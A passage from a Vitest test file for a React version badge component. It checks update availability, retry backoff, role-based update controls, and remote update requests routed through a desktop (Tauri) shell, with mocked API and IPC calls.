    expect(screen.queryByRole('button', { name: i18n.t('dashboard.skipUpdate') })).toBeNull();
    expect(screen.queryByRole('switch')).toBeNull();

    if (mode === 'standalone') {
      api.getConfig.mockResolvedValueOnce({ update: { auto_update: true, prereleases: false } });
      await act(async () => resolveVersion({ current: '3.2.12rc5', latest: '3.2.12rc6', has_update: true }));
      expect(await screen.findByText('3.2.12rc6')).toBeTruthy();
      expect(await screen.findByRole('switch', { name: i18n.t('update.setting.autoUpdate') })).toBeTruthy();
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await vi.waitFor(() => expect(api.doUpgrade).toHaveBeenCalledExactlyOnceWith({
        confirmInterrupt: true,
        targetVersion: '3.2.12rc6',
      }));
      expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    } else {
      await act(async () => resolveVersion({ current: '3.2.12rc5', latest: '10.0.0', has_update: true, managed_by: 'desktop' }));
      expect(await screen.findByText('10.0.0')).toBeTruthy();
      expect(screen.getByRole('button', { name: i18n.t('dashboard.skipUpdate') })).toBeTruthy();
      expect(api.getConfig).not.toHaveBeenCalled();
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_install', { targetVersion: '10.0.0' }));
      expect(api.doUpgrade).not.toHaveBeenCalled();
    }
  });

  it.each(['standalone', 'desktop'] as const)('recovers %s updates on retry when the initial version read fails in the desktop shell', async (mode) => {
    api.getVersion.mockRejectedValueOnce(new Error('offline'));
    Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
    Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: '3.2.12-rc.5', configurable: true });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: { invoke: desktopInvoke, transformCallback: () => 1 },
      configurable: true,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());

    fireEvent.click(screen.getByTitle('v3.2.12-rc.5'));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);

    if (mode === 'standalone') {
      api.getVersion.mockResolvedValue({ current: '3.2.12rc5', latest: '3.2.12rc6', has_update: true });
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.retry') }));
      expect(await screen.findByText('3.2.12rc6')).toBeTruthy();
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await vi.waitFor(() => expect(api.doUpgrade).toHaveBeenCalledExactlyOnceWith({
        confirmInterrupt: true,
        targetVersion: '3.2.12rc6',
      }));
      expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    } else {
      api.getVersion.mockResolvedValue({ current: '3.2.12rc5', latest: '10.0.0', has_update: true, managed_by: 'desktop' });
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.retry') }));
      expect(await screen.findByText('10.0.0')).toBeTruthy();
      fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
      await vi.waitFor(() => expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_install', { targetVersion: '10.0.0' }));
      expect(api.doUpgrade).not.toHaveBeenCalled();
    }
  });

  it.each(['desktop', 'standalone'] as const)('automatically retries a failed initial version read in the desktop shell and lights the %s update dot', async (mode) => {
    vi.useFakeTimers();
    api.getVersion.mockRejectedValueOnce(new Error('offline'));
    if (mode === 'standalone') {
      api.getVersion.mockRejectedValueOnce(new Error('still starting'));
      api.getVersion.mockResolvedValue({ current: '3.2.12rc5', latest: '3.2.12rc6', has_update: true });
    } else {
      api.getVersion.mockResolvedValue({ current: '3.2.12rc5', latest: '10.0.0', has_update: true, managed_by: 'desktop' });
    }
    Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
    Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: '3.2.12-rc.5', configurable: true });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: { invoke: desktopInvoke, transformCallback: () => 1 },
      configurable: true,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    const entry = screen.getByTitle('v3.2.12-rc.5');
    expect(api.getVersion).toHaveBeenCalledTimes(1);
    expect(entry.querySelector('.animate-pulse')).toBeNull();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);

    await act(async () => { await vi.advanceTimersByTimeAsync(4_999); });
    expect(api.getVersion).toHaveBeenCalledTimes(1);

    await act(async () => { await vi.advanceTimersByTimeAsync(1); });
    expect(api.getVersion).toHaveBeenCalledTimes(2);

    if (mode === 'standalone') {
      expect(entry.querySelector('.animate-pulse')).toBeNull();
      await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
      expect(api.getVersion).toHaveBeenCalledTimes(3);
      expect(entry.querySelector('.animate-pulse')).toBeTruthy();
      expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    } else {
      expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_state');
      expect(entry.className).toContain('text-gold-ink');
      expect(entry.querySelector('.animate-pulse')).toBeTruthy();
    }

    // Stops timed retries once versionInfo has loaded.
    const callsAfterRecovery = api.getVersion.mock.calls.length;
    await act(async () => { await vi.advanceTimersByTimeAsync(120_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(callsAfterRecovery);
  });

  it('bounds automatic initial-read retries to 5 s, 15 s, 60 s, then recovers on focus and cleans up on unmount', async () => {
    vi.useFakeTimers();
    api.getVersion.mockRejectedValue(new Error('offline'));
    Object.defineProperty(window, '__AVIBE_DESKTOP_SHELL__', { value: true, configurable: true });
    Object.defineProperty(window, '__AVIBE_DESKTOP_VERSION__', { value: '3.2.12-rc.5', configurable: true });
    Object.defineProperty(window, '__TAURI_INTERNALS__', {
      value: { invoke: desktopInvoke, transformCallback: () => 1 },
      configurable: true,
    });
    const view = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.getVersion).toHaveBeenCalledTimes(1);

    await act(async () => { await vi.advanceTimersByTimeAsync(5_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(2);
    await act(async () => { await vi.advanceTimersByTimeAsync(15_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(3);
    await act(async () => { await vi.advanceTimersByTimeAsync(60_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(4);
    await act(async () => { await vi.advanceTimersByTimeAsync(600_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(4);

    // Returning to the window retries even after the timed backoff has exhausted.
    api.getVersion.mockResolvedValue({ current: '3.2.12rc5', latest: '10.0.0', has_update: true, managed_by: 'desktop' });
    await act(async () => {
      window.dispatchEvent(new Event('focus'));
      await vi.advanceTimersByTimeAsync(0);
    });
    expect(api.getVersion).toHaveBeenCalledTimes(5);
    expect(desktopInvoke).toHaveBeenCalledWith('desktop_update_state');
    expect(screen.getByTitle('v3.2.12-rc.5').querySelector('.animate-pulse')).toBeTruthy();
    view.unmount();

    // Unmounting clears any pending retry timer.
    api.getVersion.mockReset().mockRejectedValue(new Error('offline'));
    desktopInvoke.mockClear();
    const second = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await act(async () => { await vi.advanceTimersByTimeAsync(0); });
    expect(api.getVersion).toHaveBeenCalledTimes(1);
    second.unmount();
    await act(async () => { await vi.advanceTimersByTimeAsync(120_000); });
    expect(api.getVersion).toHaveBeenCalledTimes(1);
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
  });

  it('does not probe desktop updater IPC on client projections or grant controls to non-managers for a script-adopted Runtime', async () => {
    enableClient();
    authorization.capabilities.can_manage_instance = false;
    renderInShell('3.2.12-rc.5', '3.2.12rc5', null, true, {
      current: '3.2.12rc5',
      latest: '3.2.12rc6',
      has_update: true,
    });

    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());
    publishClient({ ...localCompletion, revision: 8 });
    await act(async () => {});

    fireEvent.click(screen.getByTitle('v3.2.12-rc.5'));
    expect(await screen.findByText('3.2.12rc6')).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    expect(screen.queryByRole('switch')).toBeNull();
    expect(api.getConfig).not.toHaveBeenCalled();
    expect(api.doUpgrade).not.toHaveBeenCalled();
    expect(desktopInvoke.mock.calls.filter(([command]) => String(command).startsWith('desktop_update_'))).toEqual([]);
    const menuEvent = new Event(DESKTOP_OPEN_UPDATES_EVENT, { cancelable: true });
    expect(window.dispatchEvent(menuEvent)).toBe(true);
  });

  it('renders the desktop updater error state in the popover', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return { phase: 'error', latest: null, channel: 'stable', skippedVersion: null, interactive: false };
      }
      return undefined;
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: null,
      has_update: false,
      error: 'check failed',
      managed_by: 'desktop',
    });
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
  });

  it('renders the desktop updater disabled state in the popover', async () => {
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') {
        return { phase: 'disabled', latest: null, channel: 'stable', skippedVersion: null, interactive: false };
      }
      return undefined;
    });
    renderInShell('3.2.2-rc.13', '3.2.2rc13', null, true, {
      current: '3.2.2rc13',
      latest: null,
      has_update: false,
      error: null,
      managed_by: 'desktop',
    });
    fireEvent.click(await screen.findByTitle('v3.2.2-rc.13'));
    expect(await screen.findByText(i18n.t('update.status.disabled'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.checkFailed'))).toBeNull();
  });

  it('shows and flags the Runtime version when the shell serves another one', async () => {
    renderInShell('3.1.2-rc.3', '3.1.2rc2');
    const entry = await screen.findByTitle(
      i18n.t('dashboard.runtimeVersionSkew', { app: '3.1.2-rc.3', runtime: '3.1.2rc2' }),
    );
    expect(entry.textContent).toBe('v3.1.2rc2');
    expect(entry.className).toContain('text-gold-ink');
    expect(api.getConfig).not.toHaveBeenCalled();
  });

  it('points a browser on a desktop Runtime to the update the desktop app found', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '3.2.2rc13', latest: '3.2.3-rc.1', has_update: true, managed_by: 'desktop' });
    const entry = await openBrowserPopup('v3.2.2rc13');
    expect(await screen.findByText(i18n.t('update.status.available'))).toBeTruthy();
    expect(screen.getByText('3.2.3rc1')).toBeTruthy();
    expect(screen.queryByText(i18n.t('dashboard.desktopManagedUpdate'))).toBeNull();
    expectNoRuntimeControls();
    // One Update button on every surface; from a browser it asks the host to install.
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
    expect(api.getVersion).toHaveBeenCalledOnce();
    expect(entry.querySelector('.animate-pulse')).toBeTruthy();
  });

  it('keeps neutral desktop guidance while the desktop app has published no conclusion', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '3.2.2rc13', latest: null, has_update: false, error: null, managed_by: 'desktop' });
    const entry = await openBrowserPopup('v3.2.2rc13');
    expect(await screen.findByText(i18n.t('dashboard.desktopManagedUpdate'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.row.offered'))).toBeNull();
    expect(screen.queryByText(i18n.t('update.status.current'))).toBeNull();
    expectNoRuntimeControls();
    expect(entry.querySelector('.animate-pulse')).toBeNull();
  });

  it('rereads the version without the shared cache when the user refreshes', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '3.2.2rc13', latest: null, has_update: false, error: null, managed_by: 'desktop' });
    api.getVersion.mockResolvedValueOnce({ current: '3.2.2rc13', latest: '3.2.3', has_update: true, error: null, managed_by: 'desktop' });
    await openBrowserPopup('v3.2.2rc13');
    expect(api.getVersion).toHaveBeenLastCalledWith(undefined);
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByText(i18n.t('update.status.available'))).toBeTruthy();
    expect(api.getVersion).toHaveBeenLastCalledWith({ cache: false });
  });

  it('relays an up-to-date desktop app without update controls', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '3.2.2rc13', latest: '3.2.2-rc.13', has_update: false, error: null, managed_by: 'desktop' });
    const entry = await openBrowserPopup('v3.2.2rc13');
    expect(await screen.findByText(i18n.t('update.status.current'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('dashboard.desktopManagedUpdate'))).toBeNull();
    expectNoRuntimeControls();
    expect(entry.querySelector('.animate-pulse')).toBeNull();
  });

  it('withholds the auto-update toggle until the Runtime reports who manages it', async () => {
    let resolveVersion: (info: { current: string; latest: string; has_update: boolean; managed_by?: string }) => void = () => {};
    api.getVersion.mockImplementationOnce(() => new Promise((resolve) => { resolveVersion = resolve; }));
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(screen.getByTitle('v...'));
    await vi.waitFor(() => expect(api.getConfig).toHaveBeenCalledOnce());
    // Let the loaded setting render while the version request is still pending.
    await act(() => new Promise((resolve) => setTimeout(resolve, 0)));
    expect(screen.queryByText(i18n.t('update.setting.autoUpdate'))).toBeNull();

    resolveVersion({ current: '9.9.9', latest: '9.9.9', has_update: false });
    expect(await screen.findByText(i18n.t('update.setting.autoUpdate'))).toBeTruthy();
  });

  it('loads the auto-update setting when an editor is promoted to member', async () => {
    authorization.capabilities.can_manage_instance = false;
    authorization.capabilities.is_instance_owner = false;
    api.getVersion.mockResolvedValueOnce({ current: '9.9.9', latest: '9.9.9', has_update: false });
    const view = render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v9.9.9'));
    expect(screen.queryByText(i18n.t('update.setting.autoUpdate'))).toBeNull();
    expect(api.getConfig).not.toHaveBeenCalled();

    authorization.capabilities.can_manage_instance = true;
    view.rerender(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    await vi.waitFor(() => expect(api.getConfig).toHaveBeenCalledOnce());
    expect(await screen.findByText(i18n.t('update.setting.autoUpdate'))).toBeTruthy();
  });

  it('shows a successful upgrade warning returned in the output', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '9.9.9', latest: '10.0.0', has_update: true });
    api.doUpgrade.mockResolvedValueOnce({
      ok: true,
      message: 'Upgrade successful',
      output: 'raw installer transcript',
      activation_notice: 'Stable launcher repair is still required.',
      restarting: false,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v9.9.9'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText('Stable launcher repair is still required.')).toBeTruthy();
    expect(screen.queryByText('raw installer transcript')).toBeNull();
    expect(api.doUpgrade).toHaveBeenCalledOnce();
  });

  it('shows the deferred activation log notice without rendering raw output', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '9.9.9', latest: '10.0.0', has_update: true });
    api.doUpgrade.mockResolvedValueOnce({
      ok: true,
      message: 'Upgrade successful. Activation will complete after this process exits.',
      output: 'raw deferred helper transcript',
      activation_notice: 'The deferred activation helper will record its result in /tmp/upgrade.log.',
      restarting: false,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v9.9.9'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(/deferred activation helper/)).toBeTruthy();
    expect(screen.queryByText('raw deferred helper transcript')).toBeNull();
  });

  it('lets a later check replace a finished install that did not restart', async () => {
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true });
    api.doUpgrade.mockResolvedValueOnce({ ok: true, message: 'Upgrade successful', output: null, restarting: false });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    fireEvent.click(await screen.findByTitle('v9.9.9'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));
    expect(await screen.findByText(i18n.t('update.status.updatedTo', { version: '10.0.0' }))).toBeTruthy();

    api.getVersion.mockResolvedValue({ current: '10.0.0', latest: '10.1.0', has_update: true });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    expect(await screen.findByText(i18n.t('update.status.available'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.updatedTo', { version: '10.1.0' }))).toBeNull();
    expect(screen.getByRole('button', { name: i18n.t('update.action.update') })).toBeTruthy();
  });

  it('offers a retry when the first version read fails', async () => {
    api.getVersion.mockRejectedValueOnce(new Error('offline'));
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
    await vi.waitFor(() => expect(api.getVersion).toHaveBeenCalledOnce());
    fireEvent.click(screen.getByTitle('v...'));
    expect(await screen.findByText(i18n.t('update.status.checkFailed'))).toBeTruthy();
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.retry') }));
    expect(await screen.findByText(i18n.t('update.status.available'))).toBeTruthy();
  });

  it('keeps a clean successful banner when only raw output is returned', async () => {
    // The successful install rereads the version; this Runtime is standalone throughout.
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0', has_update: true });
    api.doUpgrade.mockResolvedValueOnce({
      ok: true,
      message: 'Upgrade successful',
      output: 'installer stdout\nShow Runtime prepared.',
      activation_notice: null,
      restarting: false,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v9.9.9'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(i18n.t('update.status.updatedTo', { version: '10.0.0' }))).toBeTruthy();
    expect(screen.queryByText(/installer stdout/)).toBeNull();
    expect(screen.queryByText(/Show Runtime prepared/)).toBeNull();
  });

  it('keeps the localized failure banner free of raw output', async () => {
    api.getVersion.mockResolvedValueOnce({ current: '9.9.9', latest: '10.0.0', has_update: true });
    api.doUpgrade.mockResolvedValueOnce({
      ok: false,
      message: '升级失败',
      output: 'raw package-manager transcript',
      activation_notice: null,
      restarting: false,
    });
    render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);

    fireEvent.click(await screen.findByTitle('v9.9.9'));
    fireEvent.click(await screen.findByRole('button', { name: i18n.t('update.action.update') }));

    expect(await screen.findByText(i18n.t('update.failure.install.title'))).toBeTruthy();
    expect(screen.queryByText('raw package-manager transcript')).toBeNull();
  });
});

// These contracts exercise the request/receipt boundary. Existing updater tests
// only covered native install/skip and cannot catch remote authorization, a
// request that waits on a second confirmation, or a disconnected host being
// mistaken for success.
const remoteReceipt = (phase: NonNullable<VersionInfo['remote_request']>['phase'], progress: number | null = null): VersionInfo => ({
  current: '9.9.9', latest: '10.0.0', has_update: true, error: null, managed_by: 'desktop',
  remote_request: { request_id: 'request-1', target: '10.0.0', phase, progress, error_code: null, updated_at: '2026-10-29T02:00:00Z' },
});

async function openTimingPopup() {
  vi.useFakeTimers();
  render(<I18nextProvider i18n={i18n}><VersionBadge /></I18nextProvider>);
  await act(() => vi.advanceTimersByTimeAsync(0));
  fireEvent.click(screen.getByTitle('v9.9.9'));
}

async function requestFromBrowser() {
  await openBrowserPopup('v9.9.9');
  fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
}

describe('remote desktop update contract', () => {
  it.each(['owner', 'member', 'editor', 'viewer'] as const)('projects %s capability to request controls and guidance', async (role) => {
    authorization.capabilities.can_manage_instance = role === 'owner' || role === 'member';
    authorization.capabilities.is_instance_owner = role === 'owner';
    await openBrowserPopup('v9.9.9');
    expect(Boolean(screen.queryByRole('button', { name: i18n.t('update.action.update') })))
      .toBe(role === 'owner' || role === 'member');
    if (role === 'editor' || role === 'viewer') {
      expect(screen.getByText(i18n.t('dashboard.desktopManagedUpdateMemberHint'))).toBeTruthy();
      expect(api.getConfig).not.toHaveBeenCalled();
    }
    expect(api.requestDesktopUpdate).not.toHaveBeenCalled();
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });

  // Clicking Update is the user's decision: one click sends the request, which
  // consents to interrupting active work, and no confirmation step follows.
  it.each(['prompt', 'install'] as const)('sends the %s request on one click and follows the authoritative result', async (delivery) => {
    api.getVersion.mockResolvedValue({ current: '9.9.9', latest: '10.0.0-rc.1', has_update: true, managed_by: 'desktop', remote_install_allowed: delivery === 'install' });
    api.requestDesktopUpdate.mockResolvedValue({ ok: true, request_id: 'request-1', delivery });
    await openBrowserPopup('v9.9.9');
    api.getVersion.mockResolvedValue({ ...remoteReceipt(delivery === 'install' ? 'downloading' : 'awaiting_host', 42), remote_install_allowed: delivery === 'install' });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.update') }));
    expect(await screen.findByText(i18n.t(delivery === 'install' ? 'update.status.downloadingProgress' : 'update.status.awaitingHost', { progress: 42 }))).toBeTruthy();
    // SemVer is sent unchanged, even though the badge normalizes display strings.
    expect(api.requestDesktopUpdate).toHaveBeenCalledExactlyOnceWith('10.0.0-rc.1', { confirmInterrupt: true });
    // The version popover is the only dialog.
    expect(screen.getAllByRole('dialog')).toHaveLength(1);
  });

  it.each(['failed', 'declined', 'expired'] as const)('renders terminal %s from a receipt', async (phase) => {
    api.getVersion.mockResolvedValue(remoteReceipt(phase));
    await openBrowserPopup('v9.9.9');
    const key = phase === 'failed' ? 'update.failure.failed.title' : phase === 'declined'
      ? 'update.failure.declined.title' : 'update.failure.expired.title';
    expect(screen.getByText(i18n.t(key))).toBeTruthy();
    expect(api.getVersion).toHaveBeenCalledTimes(1);
  });

  it('reconnects after disconnection and requires both the same receipt and resulting version', async () => {
    api.getVersion.mockResolvedValue(remoteReceipt('installing'));
    await openTimingPopup();
    api.getVersion.mockRejectedValue(new Error('disconnected'));
    await act(() => vi.advanceTimersByTimeAsync(2000));
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    api.getVersion.mockResolvedValue({ ...remoteReceipt('completed'), current: '10.0.0' });
    await act(() => vi.advanceTimersByTimeAsync(2000));
    expect(screen.getByText(i18n.t('update.status.updatedTo', { version: '10.0.0' }))).toBeTruthy();
    expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    const calls = api.getVersion.mock.calls.length;
    await act(() => vi.advanceTimersByTimeAsync(10_000));
    expect(api.getVersion).toHaveBeenCalledTimes(calls);
  });

  // Recovery must restore the request's original budget, not keep the outage
  // budget or start a fresh 35 minutes. Completion-only recovery misses both.
  it.each(['downloading', 'awaiting_host'] as const)('restores the original deadline after reconnecting to %s', async (phase) => {
    api.getVersion.mockResolvedValue(remoteReceipt(phase));
    await openTimingPopup();
    await act(() => vi.advanceTimersByTimeAsync(10 * 60_000));
    api.getVersion.mockRejectedValueOnce(new Error('disconnected'));
    await act(() => vi.advanceTimersByTimeAsync(2000));
    expect(screen.getByText(i18n.t('update.status.restartingHost'))).toBeTruthy();
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.queryByText(i18n.t('update.failure.timeout.title'))).toBeNull();
    expect(screen.getByText(i18n.t(phase === 'downloading'
      ? 'update.status.downloading'
      : 'update.status.awaitingHost'))).toBeTruthy();

    // A second outage must have its own bounded recovery and still cannot
    // extend the original deadline, even with repeated healthy receipt reads.
    api.getVersion.mockRejectedValueOnce(new Error('disconnected again'));
    await act(() => vi.advanceTimersByTimeAsync(2000));
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.queryByText(i18n.t('update.failure.timeout.title'))).toBeNull();
    await act(() => vi.advanceTimersByTimeAsync(35 * 60_000 - 10 * 60_000 - 254_000 - 1));
    expect(screen.queryByText(i18n.t('update.failure.timeout.title'))).toBeNull();
    await act(() => vi.advanceTimersByTimeAsync(1));
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    const calls = api.getVersion.mock.calls.length;
    await act(() => vi.advanceTimersByTimeAsync(10_000));
    expect(api.getVersion).toHaveBeenCalledTimes(calls);
  });

  it.each(['unreachable', 'stuck', 'wrong-version', 'hanging-read'] as const)('bounds %s reconnect and never claims success', async (mode) => {
    const info = remoteReceipt(mode === 'wrong-version' ? 'completed' : 'restarting');
    api.getVersion.mockResolvedValue(info);
    await openTimingPopup();
    if (mode === 'wrong-version') {
      expect(screen.getByText(i18n.t('update.status.verifying'))).toBeTruthy();
      expect(screen.queryByRole('button', { name: i18n.t('update.action.update') })).toBeNull();
    }
    if (mode === 'unreachable') api.getVersion.mockRejectedValue(new Error('offline'));
    if (mode === 'hanging-read') api.getVersion.mockImplementation(() => new Promise(() => {}));
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    expect(screen.queryByText(i18n.t('update.status.updatedTo', { version: '10.0.0' }))).toBeNull();
    const calls = api.getVersion.mock.calls.length;
    await act(() => vi.advanceTimersByTimeAsync(10_000));
    expect(api.getVersion).toHaveBeenCalledTimes(calls);
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });

  it.each(['not_desktop_managed', 'no_update_available', 'update_in_progress', 'desktop_shell_unavailable'] as const)('handles %s without falling back to Runtime upgrade', async (error) => {
    api.requestDesktopUpdate.mockResolvedValue({ ok: false, error });
    await requestFromBrowser();
    expect(await screen.findByRole('alert')).toBeTruthy();
    expect(api.doUpgrade).not.toHaveBeenCalled();
  });

  it('keeps a way to read the host again after an install on an older desktop app loses track of it', async () => {
    // An older desktop app publishes a phase but declares no actions.
    api.getVersion.mockResolvedValue({ ...remoteReceipt('restarting'), phase: 'available' });
    await openTimingPopup();
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    api.getVersion.mockResolvedValue({ ...remoteReceipt('failed'), phase: 'available' });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(() => vi.advanceTimersByTimeAsync(0));
    const retry = screen.getByRole('button', { name: i18n.t('update.action.retry') }) as HTMLButtonElement;
    expect(retry.disabled).toBe(false);
    expect(api.requestUpdateControl).not.toHaveBeenCalled();
  });

  it('lets a host check clear an install that lost track of the host', async () => {
    const host = { phase: 'available' as const, host_actions: ['check', 'prereleases', 'auto_update', 'install'] as VersionInfo['host_actions'] };
    api.getVersion.mockResolvedValue({ ...remoteReceipt('restarting'), ...host });
    await openTimingPopup();
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    api.requestUpdateControl.mockResolvedValueOnce({ ok: true, request_id: 'control-1' });
    api.getVersion.mockResolvedValue({
      ...remoteReceipt('failed'), ...host, checked_at: '2026-10-29T02:00:00Z',
      control_request: { request_id: 'control-1', action: 'check', enabled: null, phase: 'completed', error_code: null, updated_at: '2026-10-29T02:05:00Z' },
    });
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(() => vi.advanceTimersByTimeAsync(0));
    await act(() => vi.advanceTimersByTimeAsync(2_500));
    expect(api.requestUpdateControl).toHaveBeenCalledExactlyOnceWith('check', undefined);
    const retry = screen.getByRole('button', { name: i18n.t('update.action.retry') }) as HTMLButtonElement;
    expect(retry.disabled).toBe(false);
  });

  it.each(['failed', 'declined', 'expired'] as const)('allows retry when a manual refresh discovers %s after timeout', async (phase) => {
    api.getVersion.mockResolvedValue(remoteReceipt('restarting'));
    await openTimingPopup();
    await act(() => vi.advanceTimersByTimeAsync(125_000));
    expect(screen.getByText(i18n.t('update.failure.timeout.title'))).toBeTruthy();
    api.getVersion.mockResolvedValue(remoteReceipt(phase));
    fireEvent.click(screen.getByRole('button', { name: i18n.t('update.action.check') }));
    await act(() => vi.advanceTimersByTimeAsync(0));
    expect(screen.queryByText(i18n.t('update.failure.timeout.title'))).toBeNull();
    const requestButton = screen.getByRole('button', { name: i18n.t('update.action.retry') });
    expect((requestButton as HTMLButtonElement).disabled).toBe(false);
    fireEvent.click(requestButton);
    await act(() => vi.advanceTimersByTimeAsync(0));
    expect(api.requestDesktopUpdate).toHaveBeenCalledExactlyOnceWith('10.0.0', { confirmInterrupt: true });
  });

  // Native settlement can precede the API status-file read; both a direct
  // Ignore snapshot and an unsolicited expiry event must release refresh.
  it.each(['ignore', 'expiry'] as const)('uses native %s settlement despite a stale API receipt', async (settlement) => {
    let state: DesktopUpdateState = {
      phase: 'available', latest: '10.0.0', channel: 'stable', interactive: true, skippedVersion: null,
      remoteRequest: { requestId: 'request-1', target: '10.0.0', phase: 'awaiting_host', progress: null, errorCode: null, updatedAt: '' },
    };
    desktopInvoke.mockImplementation(async (command: string) => {
      if (command === 'desktop_update_state') return state;
      if (command === 'desktop_update_remote_decline') {
        state = { ...state, remoteRequest: { ...state.remoteRequest!, phase: 'declined' } };
      }
      return undefined;
    });
    api.getVersion.mockResolvedValue(remoteReceipt('awaiting_host'));
    renderInShell('9.9.9', '9.9.9', '10.0.0', true, remoteReceipt('awaiting_host'));
    const transformCallback = vi.fn<(handler: (event: unknown) => void) => number>(() => 1);
    Object.assign(window.__TAURI_INTERNALS__!, { transformCallback });
